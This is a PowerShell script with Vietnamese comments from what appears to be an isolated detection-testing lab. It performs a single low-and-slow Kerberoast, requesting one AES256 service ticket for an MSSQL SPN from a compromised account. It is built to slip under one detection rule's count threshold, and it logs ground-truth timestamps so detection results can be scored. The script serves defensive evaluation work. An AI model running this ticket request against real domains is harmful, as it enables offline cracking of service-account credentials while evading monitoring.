<#
.SYNOPSIS
    variant_lowslow_single_ticket_0x12.ps1  (SC2-2C, chỉ dùng ở lần thu đánh giá)
    Kerberoast xin đúng 1 vé TGS AES256 (0x12) cho MSSQLSvc từ tài khoản đã chiếm, không lặp.
    Mục đích: 1 vé nằm dưới ngưỡng đếm của SC2-V3, còn SC2-V4 vẫn bắt vì danh tính xin vé
    không thuộc whitelist (SVC_HIS_Sync tại WS01).
.NOTES
    Lab cô lập. MITRE T1558.003. Chạy sau 2B, trong ngữ cảnh tài khoản đã chiếm (ví dụ BS_BacSi001 @ WS01).
    - klist purge: vé của 2B còn trong cache thì Windows trả vé từ cache, không gửi TGS-REQ -> không có 4769.
    - END = START + Stopwatch: Get-Date trên Windows PowerShell chỉ mịn cỡ vài ms đến ~15 ms, thao tác
      nhanh hơn 1 nhịp đồng hồ sẽ cho START = END.
    - Mốc START lấy ở dòng lệnh đầu tiên: 4104 ghi toàn bộ script lúc khởi chạy, nếu Add-Type hay klist chạy chậm
      trước mốc START thì 4104 rơi ra ngoài khoảng gán nhãn (chỉ nới 5 giây) và bị tính FP.
    - Không chờ trong script. Khoảng cách 60 giây với pha 2B nằm ở guide §7.2.
    - Chỉ ghi ground truth khi xin được vé.
    Không dùng lần chạy này để tune ngưỡng V3.
#>

param(
    [string]$Spn = "MSSQLSvc/SRV02.clinic.local:1433"
)

$start = Get-Date        # lấy mốc trước mọi việc khác (xem NOTES)
$sw = [System.Diagnostics.Stopwatch]::StartNew()
$ErrorActionPreference = "Stop"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
Add-Type -AssemblyName System.IdentityModel

Write-Host "[*] [SC2-2C] Xin dung 1 ve TGS cho $Spn..." -ForegroundColor Cyan

# Purge ngay trước khi xin vé để vé của 2B không còn trong cache
klist purge | Out-Null
try {
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
}
catch {
    throw "Khong xin duoc ve, khong ghi ground truth. Kiem tra SPN $Spn da gan chua (guide muc 5). Loi: $($_.Exception.Message)"
}
$sw.Stop()
$end = $start.AddTicks($sw.Elapsed.Ticks)

"$($start.ToString('o')),SC2-2C,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2C,END"     | Add-Content -Path $GtFile

Write-Host "    START: $($start.ToString('o'))" -ForegroundColor Yellow
Write-Host "    END:   $($end.ToString('o'))  ($([math]::Round($sw.Elapsed.TotalMilliseconds, 3)) ms)" -ForegroundColor Yellow
Write-Host "[+] [SC2-2C] Xong. Kiem tra tren DC01 (guide muc 8.3): dung 1 Event 4769 toi SVC_HIS_Database trong khoang nay." -ForegroundColor Green
